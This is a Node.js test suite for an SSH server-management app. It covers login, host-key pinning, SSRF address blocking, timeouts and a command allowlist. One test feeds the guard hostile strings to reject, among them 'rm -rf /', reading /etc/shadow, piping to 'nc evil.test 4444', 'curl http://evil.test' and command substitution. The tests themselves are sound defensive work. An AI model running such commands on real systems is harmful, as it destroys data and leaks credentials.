import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import { loadConfig } from "../lib/config.js";
import { createApp } from "../lib/app.js";
import {
  ALLOWED_COMMANDS,
  PROBE_COMMAND,
  assertAllowedCommand,
  assertSafeCommand,
  isBlockedAddress,
} from "../lib/ssh.js";
import { makeKeyPair, startSshSim, startSilentServer } from "./helpers/ssh-sim.js";

const TEST_KEY = Buffer.alloc(32, 9).toString("base64");
const SETUP_CODE = "setup-code-for-ssh-tests";
const SIM_PASSWORD = "Sim!ssh-pass-7781";
const WRONG_SECRET = "Wrong!ssh-pass-0000";

async function boot(t, { env = {}, overrides = {} } = {}) {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "terminal-ssh-test-"));
  const config = loadConfig({
    dataDir,
    dbPath: ":memory:",
    port: 0,
    host: "127.0.0.1",
    setupToken: SETUP_CODE,
    ...overrides,
    env: { TERMINAL_MASTER_KEY: TEST_KEY, TERMINAL_SETUP_TOKEN: SETUP_CODE, NODE_ENV: "test", ...env },
  });
  const app = createApp(config);
  await new Promise((resolve) => app.server.listen(0, "127.0.0.1", resolve));
  const base = `http://127.0.0.1:${app.server.address().port}`;
  t.after(async () => {
    await new Promise((resolve) => app.server.close(resolve));
    app.close();
    fs.rmSync(dataDir, { recursive: true, force: true });
  });

  async function request(pathname, options = {}) {
    const headers = { ...(options.headers || {}) };
    if (options.json !== undefined) headers["Content-Type"] = "application/json";
    if (options.method && options.method !== "GET" && options.csrf !== false) {
      headers["X-Requested-With"] = "terminal";
    }
    if (options.cookie) headers.Cookie = options.cookie;
    return fetch(base + pathname, {
      method: options.method || "GET",
      headers,
      body: options.json !== undefined ? JSON.stringify(options.json) : undefined,
      redirect: "manual",
    });
  }

  async function login() {
    const res = await request("/api/auth/login", {
      method: "POST",
      json: { username: "owner", password: "correct-horse-battery" },
    });
    const setCookie = res.headers.get("set-cookie") || "";
    assert.equal(res.status, 200);
    return { cookie: setCookie.split(";")[0] };
  }

  async function setupAndLogin() {
    const res = await request("/api/auth/setup", {
      method: "POST",
      json: { setupCode: SETUP_CODE, username: "owner", password: "correct-horse-battery" },
    });
    assert.equal(res.status, 201);
    return login();
  }

  async function addServer(cookie, input) {
    const res = await request("/api/servers", { method: "POST", cookie, json: input });
    assert.equal(res.status, 201, await res.clone().text());
    return (await res.json()).server;
  }

  async function testServer(cookie, id, options = {}) {
    const res = await request(`/api/servers/${id}/test`, { method: "POST", cookie, json: {}, ...options });
    return { res, body: await res.json() };
  }

  return { app, request, login, setupAndLogin, addServer, testServer };
}

test("password and key auth work through the local simulator, with TOFU host key", async (t) => {
  const deployKey = makeKeyPair();
  const otherKey = makeKeyPair();
  const sim = await startSshSim({
    users: {
      root: { password: SIM_PASSWORD },
      deploy: { publicKey: deployKey.public },
    },
  });
  t.after(() => sim.close());

  const { app, request, setupAndLogin, addServer, testServer } = await boot(t, {
    overrides: { sshAllowedHosts: ["127.0.0.1"] },
  });
  const { cookie } = await setupAndLogin();

  // Password login.
  const passwordServer = await addServer(cookie, {
    name: "Simulator password",
    host: "127.0.0.1",
    sshPort: sim.port,
    sshUser: "root",
    authType: "password",
    secret: SIM_PASSWORD,
  });
  let { res, body } = await testServer(cookie, passwordServer.id);
  assert.equal(res.status, 200);
  assert.equal(body.ok, true, JSON.stringify(body));
  assert.equal(body.status, "online");
  assert.equal(typeof body.latencyMs, "number");
  assert.match(body.hostKey.fingerprint, /^SHA256:[A-Za-z0-9+/]+$/);
  assert.equal(body.hostKey.algorithm, "ssh-ed25519");
  assert.deepEqual(sim.commands, [PROBE_COMMAND]);

  // Test response never contains secrets.
  const text = JSON.stringify(body);
  assert.ok(!text.includes(SIM_PASSWORD));
  assert.ok(!text.includes(deployKey.private));

  // Status and host key are stored once.
  let row = app.db.prepare("SELECT status, last_error_code, last_checked_at FROM servers WHERE id = ?").get(passwordServer.id);
  assert.equal(row.status, "online");
  assert.equal(row.last_error_code, null);
  assert.ok(row.last_checked_at);
  const hostKeys = app.db.prepare("SELECT * FROM server_host_keys WHERE server_id = ?").all(passwordServer.id);
  assert.equal(hostKeys.length, 1);
  assert.equal(hostKeys[0].fingerprint, body.hostKey.fingerprint);
  assert.equal(hostKeys[0].algorithm, "ssh-ed25519");

  // Second test: same host key is accepted, no second trust record.
  ({ res, body } = await testServer(cookie, passwordServer.id));
  assert.equal(res.status, 200);
  assert.equal(body.ok, true);
  assert.equal(body.hostKey.fingerprint, hostKeys[0].fingerprint);
  const trustLogs = app.db.prepare("SELECT COUNT(*) AS n FROM audit_logs WHERE action = 'server.host_key_trusted'").get().n;
  assert.equal(trustLogs, 1);

  // Key login.
  const keyServer = await addServer(cookie, {
    name: "Simulator key",
    host: "127.0.0.1",
    sshPort: sim.port,
    sshUser: "deploy",
    authType: "key",
    secret: deployKey.private,
  });
  ({ res, body } = await testServer(cookie, keyServer.id));
  assert.equal(res.status, 200);
  assert.equal(body.ok, true, JSON.stringify(body));
  assert.equal(body.status, "online");

  // Wrong password.
  const badPass = await addServer(cookie, {
    name: "Wrong password",
    host: "127.0.0.1",
    sshPort: sim.port,
    sshUser: "root",
    authType: "password",
    secret: WRONG_SECRET,
  });
  ({ res, body } = await testServer(cookie, badPass.id));
  assert.equal(res.status, 200);
  assert.equal(body.ok, false);
  assert.equal(body.status, "auth_failed");
  assert.equal(body.error.code, "ssh_auth_failed");
  row = app.db.prepare("SELECT status, last_error_code FROM servers WHERE id = ?").get(badPass.id);
  assert.equal(row.status, "auth_failed");
  assert.equal(row.last_error_code, "ssh_auth_failed");
  assert.equal(app.db.prepare("SELECT COUNT(*) AS n FROM server_host_keys WHERE server_id = ?").get(badPass.id).n, 0);

  // Wrong key.
  const badKey = await addServer(cookie, {
    name: "Wrong key",
    host: "127.0.0.1",
    sshPort: sim.port,
    sshUser: "deploy",
    authType: "key",
    secret: otherKey.private,
  });
  ({ res, body } = await testServer(cookie, badKey.id));
  assert.equal(res.status, 200);
  assert.equal(body.ok, false);
  assert.equal(body.error.code, "ssh_auth_failed");

  // No secret leaked into dashboard, server list or audit log.
  for (const p of ["/api/dashboard", "/api/servers", "/api/audit"]) {
    res = await request(p, { cookie });
    assert.equal(res.status, 200);
    const bodyText = await res.text();
    for (const secret of [SIM_PASSWORD, WRONG_SECRET, deployKey.private, otherKey.private]) {
      assert.ok(!bodyText.includes(secret), `${p} leaked a secret`);
    }
  }

  // Audit covers success, failure and trust events.
  const actions = app.db.prepare("SELECT DISTINCT action FROM audit_logs").all().map((r) => r.action);
  for (const action of ["server.test", "server.test_failed", "server.host_key_trusted"]) {
    assert.ok(actions.includes(action), action);
  }

  // Test route requires login and CSRF header.
  res = await request(`/api/servers/${passwordServer.id}/test`, { method: "POST", json: {} });
  assert.equal(res.status, 401);
  res = await request(`/api/servers/${passwordServer.id}/test`, { method: "POST", cookie, csrf: false, json: {} });
  assert.equal(res.status, 403);
  ({ res } = await testServer(cookie, "00000000-0000-4000-8000-000000000000"));
  assert.equal(res.status, 404);
});

test("a changed host key stops the connection before any command runs", async (t) => {
  const sim1 = await startSshSim({ users: { root: { password: SIM_PASSWORD } } });
  t.after(() => sim1.close().catch(() => {}));

  const { app, setupAndLogin, addServer, testServer } = await boot(t, {
    overrides: { sshAllowedHosts: ["127.0.0.1"] },
  });
  const { cookie } = await setupAndLogin();
  const server = await addServer(cookie, {
    name: "Host key test",
    host: "127.0.0.1",
    sshPort: sim1.port,
    sshUser: "root",
    authType: "password",
    secret: SIM_PASSWORD,
  });

  let { res, body } = await testServer(cookie, server.id);
  assert.equal(res.status, 200);
  assert.equal(body.ok, true, JSON.stringify(body));
  const trustedFingerprint = body.hostKey.fingerprint;

  // Same address and port, but a different host key.
  await sim1.close();
  const sim2 = await startSshSim({ port: sim1.port, users: { root: { password: SIM_PASSWORD } } });
  t.after(() => sim2.close());

  ({ res, body } = await testServer(cookie, server.id));
  assert.equal(res.status, 200);
  assert.equal(body.ok, false);
  assert.equal(body.error.code, "ssh_host_key_changed");
  assert.equal(sim2.commands.length, 0, "no command may run after a host key mismatch");
  assert.equal(sim2.state.connections, 1);

  // The trusted key is unchanged and the failure is recorded.
  const stored = app.db.prepare("SELECT fingerprint FROM server_host_keys WHERE server_id = ?").get(server.id);
  assert.equal(stored.fingerprint, trustedFingerprint);
  const row = app.db.prepare("SELECT status, last_error_code FROM servers WHERE id = ?").get(server.id);
  assert.equal(row.status, "offline");
  assert.equal(row.last_error_code, "ssh_host_key_changed");
});

test("private, loopback and metadata targets are blocked unless allowlisted", async (t) => {
  const sim = await startSshSim({ users: { root: { password: SIM_PASSWORD } } });
  t.after(() => sim.close());

  const { app, setupAndLogin, addServer, testServer } = await boot(t);
  const { cookie } = await setupAndLogin();

  const targets = [
    { host: "127.0.0.1", sshUser: "root" },
    { host: "10.0.0.5", sshUser: "root" },
    { host: "172.16.4.4", sshUser: "root" },
    { host: "192.168.1.10", sshUser: "root" },
    { host: "169.254.169.254", sshUser: "root" },
    { host: "::1", sshUser: "root" },
    { host: "fd00::5", sshUser: "root" },
    { host: "localhost", sshUser: "root" },
  ];
  for (const target of targets) {
    const server = await addServer(cookie, {
      name: "Blocked " + target.host,
      host: target.host,
      sshPort: sim.port,
      authType: "password",
      secret: SIM_PASSWORD,
      ...target,
    });
    const { res, body } = await testServer(cookie, server.id);
    assert.equal(res.status, 403, target.host + " " + JSON.stringify(body));
    assert.equal(body.error, "ssh_host_blocked");
    const row = app.db.prepare("SELECT status, last_checked_at FROM servers WHERE id = ?").get(server.id);
    assert.equal(row.status, "pending", target.host);
    assert.equal(row.last_checked_at, null);
  }
  assert.equal(sim.state.connections, 0, "blocked targets must never open a TCP connection");
  assert.equal(sim.commands.length, 0);

  const blockedLogs = app.db.prepare("SELECT COUNT(*) AS n FROM audit_logs WHERE action = 'server.test_blocked'").get().n;
  assert.equal(blockedLogs, targets.length);

  // Policy helper sanity for IPv4-mapped and NAT64 IPv6 addresses.
  for (const address of ["0.0.0.0", "100.64.0.1", "198.18.0.1", "224.0.0.1", "255.255.255.255", "::", "fe80::1", "ff02::1", "::ffff:127.0.0.1", "::ffff:10.0.0.1", "64:ff9b::a00:1"]) {
    assert.equal(isBlockedAddress(address), true, address);
  }
  for (const address of ["8.8.8.8", "203.0.113.10", "2001:4860:4860::8888", "::ffff:8.8.8.8"]) {
    assert.equal(isBlockedAddress(address), false, address);
  }
});

test("connection failures are reported with safe errors", async (t) => {
  // A port with nothing listening.
  const probe = net.createServer();
  await new Promise((resolve) => probe.listen(0, "127.0.0.1", resolve));
  const closedPort = probe.address().port;
  await new Promise((resolve) => probe.close(resolve));

  const silent = await startSilentServer();
  t.after(() => silent.close());

  const { app, setupAndLogin, addServer, testServer } = await boot(t, {
    overrides: { sshAllowedHosts: ["127.0.0.1"], sshConnectTimeoutMs: 400 },
  });
  const { cookie } = await setupAndLogin();

  // Connection refused.
  const refused = await addServer(cookie, {
    name: "Refused",
    host: "127.0.0.1",
    sshPort: closedPort,
    sshUser: "root",
    authType: "password",
    secret: SIM_PASSWORD,
  });
  let { res, body } = await testServer(cookie, refused.id);
  assert.equal(res.status, 200);
  assert.equal(body.ok, false);
  assert.equal(body.error.code, "ssh_connect_failed");
  assert.equal(body.status, "offline");
  assert.ok(!JSON.stringify(body).includes(SIM_PASSWORD));

  // Server accepts TCP but never sends an SSH banner.
  const stalled = await addServer(cookie, {
    name: "Stalled",
    host: "127.0.0.1",
    sshPort: silent.port,
    sshUser: "root",
    authType: "password",
    secret: SIM_PASSWORD,
  });
  const startedAt = Date.now();
  ({ res, body } = await testServer(cookie, stalled.id));
  const elapsed = Date.now() - startedAt;
  assert.equal(res.status, 200);
  assert.equal(body.ok, false);
  assert.equal(body.error.code, "ssh_timeout");
  assert.ok(elapsed < 5000, "timeout must be enforced quickly, took " + elapsed + "ms");
  assert.equal(app.db.prepare("SELECT status FROM servers WHERE id = ?").get(stalled.id).status, "offline");
  assert.equal(app.db.prepare("SELECT last_error_code FROM servers WHERE id = ?").get(stalled.id).last_error_code, "ssh_timeout");
});

test("remote failures, output limits and command guards", async (t) => {
  const failingSim = await startSshSim({
    users: { root: { password: SIM_PASSWORD } },
    exec: () => ({ stderr: "probe failed\n", exitCode: 1 }),
  });
  const noisySim = await startSshSim({
    users: { root: { password: SIM_PASSWORD } },
    exec: () => ({ stdout: "x".repeat(200000), exitCode: 0 }),
  });
  t.after(() => failingSim.close());
  t.after(() => noisySim.close());

  const { app, setupAndLogin, addServer, testServer } = await boot(t, {
    overrides: { sshAllowedHosts: ["127.0.0.1"], sshMaxOutputBytes: 1024, sshCommandTimeoutMs: 2000 },
  });
  const { cookie } = await setupAndLogin();

  const failing = await addServer(cookie, {
    name: "Probe fails",
    host: "127.0.0.1",
    sshPort: failingSim.port,
    sshUser: "root",
    authType: "password",
    secret: SIM_PASSWORD,
  });
  let { res, body } = await testServer(cookie, failing.id);
  assert.equal(res.status, 200);
  assert.equal(body.ok, false);
  assert.equal(body.error.code, "ssh_exec_failed");
  assert.equal(failingSim.commands.length, 1);

  const noisy = await addServer(cookie, {
    name: "Huge output",
    host: "127.0.0.1",
    sshPort: noisySim.port,
    sshUser: "root",
    authType: "password",
    secret: SIM_PASSWORD,
  });
  ({ res, body } = await testServer(cookie, noisy.id));
  assert.equal(res.status, 200);
  assert.equal(body.ok, false);
  assert.equal(body.error.code, "ssh_output_limit");
  assert.equal(app.db.prepare("SELECT status FROM servers WHERE id = ?").get(noisy.id).status, "offline");

  // Only fixed commands are allowed. Shell metacharacters and other commands are rejected.
  assert.deepEqual([...ALLOWED_COMMANDS], [PROBE_COMMAND, "uname -m", "id -u", "bash -s"]);
  assert.equal(assertAllowedCommand(PROBE_COMMAND), PROBE_COMMAND);
  for (const command of [
    "rm -rf /",
    "uname -s; rm -rf /",
    "uname -s && cat /etc/shadow",
    "uname -s | nc evil.test 4444",
    "uname -s\nrm -rf /",
    "uname -s $(id)",
    "uname -s `id`",
    "curl http://evil.test",
    "",
    "Uname -s",
  ]) {
    assert.throws(() => assertAllowedCommand(command), (err) => err.code === "ssh_command_blocked", command);
  }
  assert.throws(() => assertSafeCommand("uname -s; id"), (err) => err.code === "ssh_command_blocked");
});

test("target with a missing credential fails cleanly", async (t) => {
  const { app, setupAndLogin, addServer, testServer } = await boot(t, {
    overrides: { sshAllowedHosts: ["127.0.0.1"] },
  });
  const { cookie } = await setupAndLogin();
  const server = await addServer(cookie, {
    name: "No credential",
    host: "127.0.0.1",
    sshPort: 1,
    sshUser: "root",
    authType: "password",
    secret: SIM_PASSWORD,
  });
  app.db.prepare("DELETE FROM server_credentials WHERE server_id = ?").run(server.id);
  const { res, body } = await testServer(cookie, server.id);
  assert.equal(res.status, 409);
  assert.equal(body.error, "ssh_credential_missing");
});
